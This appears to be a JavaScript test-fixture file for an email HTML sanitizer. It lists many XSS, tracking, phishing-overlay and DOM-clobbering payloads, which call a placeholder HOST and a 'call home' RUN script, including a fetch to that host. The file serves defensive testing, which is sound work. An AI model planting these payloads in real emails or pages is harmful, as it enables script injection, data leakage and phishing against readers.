// HTML as an attacker writes it, which jmail-email has NOT made safe. "HOST" becomes an address of its own
// for each, and "RUN" a script that marks the app's page and calls home.
//   press: what the user presses. link: pressing it may open that address in a new tab, and do nothing else.
//   inert: why it does nothing even with the defences off.
const css = (rules) => `<style>${rules}</style><p>Hi</p>`;

module.exports = {
  "script element": { html: `<script>RUN</script><script src="https://HOST/a.js"></script>`, inert: "innerHTML never runs one" },
  "img onerror": { html: `<img src="x" onerror="RUN">` },
  "details ontoggle": { html: `<details open ontoggle="RUN"><summary>a</summary></details>` },
  "autofocus onfocus": { html: `<input autofocus onfocus="RUN"><button id="b" onclick="RUN" onfocus="RUN">b</button>`, press: ["#b"] },
  "onanimationstart": { html: `<style>@keyframes k{}</style><p style="animation:k 1s" onanimationstart="RUN">a</p>` },
  "svg events": { html: `<svg onload="RUN"><image href="x" onerror="RUN"/></svg>` },
  "svg script": { html: `<svg><script href="https://HOST/a.js"></script><script>RUN</script></svg>`, inert: "innerHTML never runs one" },
  "svg link": { html: `<svg width="90" height="30"><a id="b" xlink:href="javascript:RUN"><text y="20">press</text></a></svg>`, press: ["#b text"] },
  "svg link that is animated": {
    html: `<svg width="90" height="30"><a id="b"><animate attributeName="href" values="javascript:RUN"/><text y="20">press</text></a></svg>`, press: ["#b text"],
  },
  "svg use and image": { html: `<svg><image href="https://HOST/a.png" width="9" height="9"/><use href="https://HOST/b.svg#a"/></svg>` },
  "javascript: links": {
    html: `<a id="a" href="javascript:RUN">a</a> <a id="b" target="_self" href="javascript:RUN">b</a> <a id="c" target="_top" href="javascript:RUN">c</a> <a id="d" target="_blank" rel="opener" href="javascript:opener.RUN">d</a>`,
    press: ["#a", "#b", "#c", "#d"],
  },
  "data: link": { html: `<a id="a" href="data:text/html,<script>fetch('https://HOST/')</script>">a</a>`, press: ["#a"], inert: "browsers open no data: page" },
  "meta refresh": { html: `<meta http-equiv="refresh" content="0;url=https://HOST/">` },
  "iframe": { html: `<iframe src="https://HOST/"></iframe>` },
  "iframe srcdoc": { html: `<iframe srcdoc="<script>RUN</script><img src='https://HOST/a.png'>"></iframe>` },
  "iframe javascript:": { html: `<iframe src="javascript:RUN"></iframe>` },
  "iframe of the app": { html: `<iframe src="/" onload="RUN"></iframe>` },
  "object": { html: `<object data="https://HOST/"></object>` },
  "embed": { html: `<embed src="https://HOST/">` },
  "form": { html: `<form action="https://HOST/"><input name="a" value="b"><button id="b">Send</button></form>`, press: ["#b"] },
  "form to the whole tab": { html: `<form action="https://HOST/" target="_top"><button id="b">Send</button></form>`, press: ["#b"] },
  "form with a script": { html: `<form action="javascript:RUN" target="_self"><button id="b">Send</button></form>`, press: ["#b"] },
  "button with an address": { html: `<form><button id="b" formaction="https://HOST/" formtarget="_blank">Send</button></form>`, press: ["#b"] },
  "remote pictures": {
    html: `<img src="https://HOST/a.png"><img srcset="https://HOST/b.png 1x"><picture><source srcset="https://HOST/c.png"><img></picture><input type="image" src="https://HOST/d.png"><table background="https://HOST/e.png"><tr><td>a</table>`,
  },
  "marked pictures with tricks": {
    html: `<meta name="referrer" content="unsafe-url"><img data-remote-src="https://HOST/b.png" referrerpolicy="unsafe-url" onerror="RUN" onload="RUN" loading="lazy"><img data-remote-src="https://HOST/c.svg"><img data-remote-src="javascript:RUN"><img data-file="javascript:RUN">`,
    inert: "it isn't asked for before the press",
  },
  "limits of its own": {
    html: `<meta http-equiv="Content-Security-Policy" content="default-src *; img-src *; script-src * 'unsafe-inline'"><img src="https://HOST/a.png" onload="RUN">`,
  },
  "picture that is a script": { html: `<img src="https://HOST/a.svg"><svg><image href="https://HOST/b.svg" width="9" height="9"/></svg>` },
  "video and audio": { html: `<video src="https://HOST/a.mp4" poster="https://HOST/a.png" autoplay></video><audio src="https://HOST/a.mp3" autoplay></audio>` },
  "link elements": {
    html: ["stylesheet", "icon", "preload", "prefetch", "preconnect", "dns-prefetch", "modulepreload", "manifest"]
      .map((rel) => `<link rel="${rel}" as="image" href="https://HOST/${rel}">`).join(""),
  },
  "css url()": { html: css(`p{background:url(https://HOST/a.png);cursor:url(https://HOST/b.cur),auto}p::after{content:url(https://HOST/c.png)}`) },
  "css image-set()": { html: `<p style="background-image:image-set('https://HOST/a.png' 1x)">Hi</p>` },
  "css @import": { html: css(`@import "https://HOST/a.css";`) },
  "css font": { html: css(`@font-face{font-family:f;src:url(https://HOST/a.woff2)}p{font-family:f}`) },
  "base": { html: `<base href="https://HOST/" target="_self"><img src="a.png">` },
  "plain link": { html: `<a id="b" href="https://HOST/">b</a>`, press: ["#b"], link: true },
  "link to this frame": { html: `<a id="b" target="_self" href="https://HOST/">b</a>`, press: ["#b"], link: true },
  "link to the whole tab": { html: `<a id="b" target="_top" href="https://HOST/">b</a>`, press: ["#b"], link: true },
  "link that keeps a hold": { html: `<a id="b" target="x" rel="opener" href="https://HOST/">b</a>`, press: ["#b"], link: true },
  "svg link that keeps a hold": {
    html: `<svg width="90" height="30"><a id="b" target="x" rel="opener" href="https://HOST/"><text y="20">press</text></a></svg>`, press: ["#b text"], link: true,
  },
  "area that keeps a hold": {
    html: `<img usemap="#m" width="50" height="50" src="data:image/gif;base64,R0lGODlhAQABAAAAACw="><map name="m"><area id="b" shape="rect" coords="0,0,50,50" target="x" rel="opener" href="https://HOST/"></map>`,
    press: ["[usemap]"], link: true,
  },
  "link that says where from": { html: `<meta name="referrer" content="unsafe-url"><a id="b" referrerpolicy="unsafe-url" href="https://HOST/">b</a>`, press: ["#b"], link: true },
  "link with a ping": { html: `<a id="b" ping="https://HOST/ping" href="https://HOST/">b</a>`, press: ["#b"], link: true },
  "cover over the app": {
    html: `<div style="position:fixed;inset:-9999px;z-index:2147483647;background:#f00">Log in again</div><div style="position:absolute;top:-500px;margin:-900px;width:9999px;height:9999px;background:#f00">x</div>`,
    inert: "a frame can't draw outside itself",
  },
  "style for the app": { html: css(`*,body,.page,h1,header{display:none!important}:root{--card:red;--ink:red}`), inert: "a frame's styles stay in it" },
  "ids of the app": { html: `<div id="app">a</div><form id="email" name="body"><input name="getBoundingClientRect"></form><img name="querySelector"><img name="head"><img name="importNode"><img name="createElement">`, inert: "the page is another one" },
};
